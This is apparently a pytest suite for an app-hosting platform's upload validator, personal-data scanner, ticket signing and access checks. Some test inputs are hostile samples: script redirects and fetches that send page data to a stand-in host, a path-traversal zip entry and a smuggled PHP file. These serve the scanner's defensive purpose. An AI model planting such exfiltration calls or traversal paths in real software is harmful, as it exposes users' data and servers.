import io
import time
import zipfile
from dataclasses import replace

import pytest

from marsa import bundle, config, scan, tickets


def test_ticket_roundtrip_and_expiry():
    t = tickets.issue("abcdefgh12", "alice", True, 900, 36000)
    v = tickets.verify(t, "abcdefgh12")
    assert v and v.user == "alice" and v.write and v.tab
    assert tickets.verify(t, "otherapp99") is None
    assert tickets.verify(t[:-2] + "xx", "abcdefgh12") is None
    old = tickets.issue("abcdefgh12", "alice", False, 900, 36000, tab="tab1", now=time.time() - 1000)
    assert tickets.verify(old, "abcdefgh12") is None
    d = tickets.decode(old, "abcdefgh12", allow_expired=True)
    assert d and d.tab == "tab1"


def test_ticket_renew_capped_by_max():
    t = tickets.verify(tickets.issue("abcdefgh12", "bob", False, 900, 1000), "abcdefgh12")
    r = tickets.verify(tickets.renew(t, 900, now=time.time() + 500), "abcdefgh12", now=time.time() + 500)
    assert r.exp <= r.max and r.tab == t.tab


def test_mask():
    assert tickets.mask("/a/x1/t/SECRET.sig/index.html") == "/a/x1/t/***/index.html"


def _zip(files):
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        for k, v in files.items():
            z.writestr(k, v)
    return b.getvalue()


def test_unpack_rules():
    assert bundle.unpack("x.html", b"<p>") == {"index.html": b"<p>"}
    files = bundle.unpack("a.zip", _zip({"myapp/index.html": "<p>", "myapp/css/s.css": "a{}", "__MACOSX/x": "y"}))
    assert set(files) == {"index.html", "css/s.css"}
    with pytest.raises(bundle.InvalidUpload) as e:
        bundle.unpack("a.zip", _zip({"index.html": "x", "run.php": "<?php"}))
    assert "run.php" in e.value.reasons[0]
    with pytest.raises(bundle.InvalidUpload):
        bundle.unpack("a.zip", _zip({"../evil.html": "x"}))
    with pytest.raises(bundle.InvalidUpload):
        bundle.unpack("a.exe", b"MZ")


def test_script_inserted_once_with_relative_depth():
    out = bundle.served_copy({"index.html": b"<html><head><title>t</title></head></html>",
                              "sub/p.html": b"<!doctype html><p>x"})
    assert out["index.html"].count(b"_marsa/storage.js") == 1
    assert b'src="../_marsa/storage.js"' in out["sub/p.html"]
    again = bundle.served_copy({"index.html": out["index.html"]})
    assert again["index.html"].count(b"_marsa/storage.js") == 1


def test_scan_personal_data_and_arabic_digits():
    # 1000000008 passes the Saudi ID checksum; written in Arabic-Indic digits too.
    html = ("<script>var staff=[" + ",".join('{"name":"N%d","id":1}' % i for i in range(6)) + "];"
            "var id='1000000008'; var id2='١٠٠٠٠٠٠٠٠٨'; var m='0551234567'; var e='someone@corp.sa';"
            "var iban='SA03 8000 0000 6080 1016 7519';</script>")
    f = scan.scan({"index.html": html.encode()}, [], ["apps.localhost"])
    rules = [x["rule"] for x in f if x["category"] == "personal_data"]
    assert rules.count("saudi_id") == 2 and "phone" in rules and "email" in rules and "iban" in rules and "name_table" in rules
    assert all("1000000008" not in x["detail"] for x in f)


def test_scan_outside_calls_fixed_address_rule():
    html = """<link href="https://fonts.googleapis.com/css2?family=X" rel=stylesheet>
    <script src="https://cdn.example.net/lib.js"></script>
    <script>fetch("https://open.er-api.com/v6/latest/USD");
    fetch(`https://open.er-api.com/v6/latest/${cur}`);
    fetch("https://open.er-api.com/v6/x", {method: "POST", body: data});</script>"""
    f = [x for x in scan.scan({"index.html": html.encode()}, ["https://fonts.googleapis.com", "https://open.er-api.com"], [])
         if x["category"] == "outside_call"]
    passes = [x["passes"] for x in f]
    assert passes == [True, False, True, False, False], f


def test_summary_review_rules():
    f = [{"category": "personal_data"}, {"category": "outside_call", "passes": False}]
    assert scan.summarize(f, False, ["personal_data"])["needs_review"]
    assert not scan.summarize(f[1:], False, ["personal_data"])["needs_review"]
    assert scan.summarize([], True, ["personal_data"])["needs_review"]


# ------------------------------------------------------------------ signing key
@pytest.mark.parametrize("bad", ["", "dev-only-secret-change-me", "short", "# REQUIRED: 64 random characters (openssl rand -hex 32)"])
def test_signing_key_must_be_real(bad):
    cfg = replace(config.get_config(), secret=bad, test_hooks=False)
    assert config.secret_problem(cfg)
    assert config.secret_problem(replace(cfg, secret="0123456789abcdef" * 4)) is None


def test_api_refuses_to_start_without_a_signing_key(monkeypatch):
    pytest.importorskip("fastapi")
    from marsa import db, main
    monkeypatch.setattr(main, "cfg", replace(config.get_config(), secret="", test_hooks=False, role="api"))
    monkeypatch.setattr(db, "prepare", lambda: pytest.fail("reached the database"))
    with pytest.raises(RuntimeError, match="MARSA_SECRET is empty"):
        main.startup()


# ------------------------------------------------------------------ scan
def _personal(files):
    return [x for x in scan.scan(files, [], []) if x["category"] == "personal_data"]


def _table(title, n):
    return ("<table><tr><th>No</th><th>" + title + "</th></tr>"
            + "".join(f"<tr><td>{i}<td><b>Person {i}</b></tr>" for i in range(n)) + "</table>").encode()


@pytest.mark.parametrize("title", ["Name", "Employee name", "<span>Full Name</span>", "الاسم", "اسم الموظف"])
def test_scan_names_in_html_table(title):
    f = _personal({"index.html": _table(title, 50)})
    assert [x["rule"] for x in f] == ["name_table"] and "50 rows" in f[0]["detail"]


def test_scan_leaves_other_tables_alone():
    assert not _personal({"index.html": _table("Region", 50)})
    assert not _personal({"index.html": _table("Name", 3)})
    assert not _personal({"a.js": b"var tabs=['Home','Name'];draw(tabs)"})


def test_scan_names_in_code_rows():
    rows = ",".join("['Person %d','HR']" % i for i in range(50))
    assert _personal({"a.js": f"var h=['Name','Department'];var r=[{rows}]".encode()})


def test_scan_reads_utf16_and_spaced_phones():
    assert _personal({"index.html": "<script>var id='1000000008'</script>".encode("utf-16")})
    assert len(_personal({"index.html": b"<p>055 123 4567</p><p>+966 55 123 4567</p>"})) == 2


@pytest.mark.parametrize("code, rule", [
    ("<script>location.href='https://out.example.net/?d='+data</script>", "redirect"),
    ("<script>window.location.assign(`https://out.example.net/${data}`)</script>", "redirect"),
    ("<meta http-equiv=refresh content='0;url=https://out.example.net/'>", "redirect"),
    ("<a class=x href='https://out.example.net/'>x</a>", "link"),
    ("<script type=module>import x from 'https://out.example.net/x.js'</script>", "script_import"),
    ("<script>const u='https://out.example.net/x.json';fetch(u)</script>", "address_in_code"),
])
def test_scan_lists_every_way_out(code, rule):
    f = [x for x in scan.scan({"index.html": code.encode()}, [], []) if x["category"] == "outside_call"]
    assert [(x["rule"], x["passes"]) for x in f] == [(rule, False)]


# ------------------------------------------------------------------ database role
def test_platform_role_cannot_change_the_audit_log():
    pytest.importorskip("psycopg")
    from marsa import db
    g = db.grants('mar"sa')
    assert all('"mar""sa"' in q for q in g)
    assert g[-2].startswith("revoke update, delete, truncate on audit_log")


# ------------------------------------------------------------------ access as it is now
def test_groups_come_from_keycloak_not_from_sign_in(monkeypatch):
    pytest.importorskip("fastapi")
    from marsa import auth
    state = {"enabled": True, "groups": ["hr-team"], "down": False}

    def get(path, **params):
        if state["down"]:
            raise OSError
        if path == "/users":
            return [{"id": "1", "username": "bob", "enabled": state["enabled"]}]
        return [{"name": g} for g in state["groups"]]

    now = [1_000_000.0]
    monkeypatch.setattr(auth, "service_get", get)
    monkeypatch.setattr(auth.time, "time", lambda: now[0])
    auth._accounts.clear()
    wait = config.get_config().access_recheck_s + 1
    assert auth.live_groups("Bob") == ["hr-team"]
    state["groups"] = []
    assert auth.live_groups("bob") == ["hr-team"]          # within the recheck time
    now[0] += wait
    assert auth.live_groups("bob") == []
    state["down"] = True
    now[0] += wait
    assert auth.live_groups("bob") == []                   # last answer, for a while
    now[0] += auth.DIRECTORY_GRACE_S
    with pytest.raises(auth.DirectoryUnavailable):
        auth.live_groups("bob")
    state.update(down=False, enabled=False)
    assert auth.live_groups("bob") is None
    auth._accounts.clear()
